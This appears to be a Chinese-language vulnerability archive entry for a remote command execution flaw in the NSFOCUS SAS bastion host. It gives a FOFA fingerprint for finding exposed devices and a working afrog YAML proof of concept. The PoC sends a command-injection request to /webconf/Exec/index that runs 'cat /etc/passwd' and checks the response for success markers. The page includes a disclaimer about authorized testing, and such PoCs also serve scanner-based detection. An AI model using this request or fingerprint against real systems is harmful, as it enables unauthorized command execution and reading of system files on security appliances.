---
title: 'nsfocus-sas-exec-rce: 绿盟 SAS堡垒机 Exec 远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: 绿盟
product: nsfocus SAS堡垒机
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/nsfocus-sas-exec-rce.yaml
biupoc_url: https://poc.biu.life/ti/pSGMRmXAS6_p6iQ-j2Vc2HCgwC6uSZIQ29inrgeFptrDDMyH7QSWcTvPYfSWRgJwl1moHC4lkAjtXWeUSjQhPFeP7FVPyVMYUEij-qhyrtKHzzlHSwIdxf4almVIlso-oEQ
references:
- https://github.com/ibaiw/2023Hvv/blob/main/%E7%BB%BF%E7%9B%9F%20SAS%E5%A0%A1%E5%9E%92%E6%9C%BA%20Exec%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/webapp/%E7%BB%BF%E7%9B%9F/%E7%BB%BF%E7%9B%9F%20SAS%E5%A0%A1%E5%9E%92%E6%9C%BA%20Exec%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
- https://bbs.decoyit.com/thread-591-1-1.html
- https://stack.chaitin.com/vuldb/detail/fc228855-e3f2-42d8-a5d5-6b05f0e6eee1
- https://github.com/MD-SEC/MDPOCS/blob/main/NsFocus_SAS_Exec_Rce_Poc.py
- https://github.com/ibaiw/2023Hvv/blob/main/%E7%BB%BF%E7%9B%9Fsas%E5%AE%89%E5%85%A8%E5%AE%A1%E8%AE%A1%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/thatformat/Hvv2023/blob/main/%E7%BB%BF%E7%9B%9F%20SAS%E5%A0%A1%E5%9E%92%E6%9C%BA%20local_user.php%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E.txt
---

# nsfocus-sas-exec-rce: 绿盟 SAS堡垒机 Exec 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pSGMRmXAS6_p6iQ-j2Vc2HCgwC6uSZIQ29inrgeFptrDDMyH7QSWcTvPYfSWRgJwl1moHC4lkAjtXWeUSjQhPFeP7FVPyVMYUEij-qhyrtKHzzlHSwIdxf4almVIlso-oEQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：nsfocus SAS堡垒机
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

绿盟 SAS堡垒机 Exec 远程命令执行漏洞fofa: body="'/needUsbkey.php?username='"

## PoC

```yaml
id: nsfocus-sas-exec-rce

info:
  name: 绿盟 SAS堡垒机 Exec 远程命令执行漏洞
  author: peiqi
  severity: high
  verified: true
  description: |-
    绿盟 SAS堡垒机 Exec 远程命令执行漏洞
    fofa: body="'/needUsbkey.php?username='"
  reference:
    - https://peiqi.wgpsec.org/wiki/webapp/绿盟/绿盟%20SAS堡垒机%20Exec%20远程命令执行漏洞.html
  tags: nsfocus,rce
  created: 2023/08/10

rules:
  r0:
    request:
      method: GET
      path: /webconf/Exec/index?cmd=cat%20/etc/passwd
    expression: response.status == 200 && response.body.bcontains(b'<code>200</code>') && response.body.bcontains(b'WEBSVC OK')
expression: r0()
```

独立文件：[`pocs/2025/2025_nsfocus-sas-exec-rce-绿盟-sas堡垒机-exec-远程命令执行漏洞.yaml`](../../pocs/2025/2025_nsfocus-sas-exec-rce-绿盟-sas堡垒机-exec-远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/nsfocus-sas-exec-rce.yaml
- https://github.com/ibaiw/2023Hvv/blob/main/%E7%BB%BF%E7%9B%9F%20SAS%E5%A0%A1%E5%9E%92%E6%9C%BA%20Exec%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/webapp/%E7%BB%BF%E7%9B%9F/%E7%BB%BF%E7%9B%9F%20SAS%E5%A0%A1%E5%9E%92%E6%9C%BA%20Exec%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
- https://bbs.decoyit.com/thread-591-1-1.html
- https://stack.chaitin.com/vuldb/detail/fc228855-e3f2-42d8-a5d5-6b05f0e6eee1
- https://github.com/MD-SEC/MDPOCS/blob/main/NsFocus_SAS_Exec_Rce_Poc.py
- https://github.com/ibaiw/2023Hvv/blob/main/%E7%BB%BF%E7%9B%9Fsas%E5%AE%89%E5%85%A8%E5%AE%A1%E8%AE%A1%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/thatformat/Hvv2023/blob/main/%E7%BB%BF%E7%9B%9F%20SAS%E5%A0%A1%E5%9E%92%E6%9C%BA%20local_user.php%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E.txt
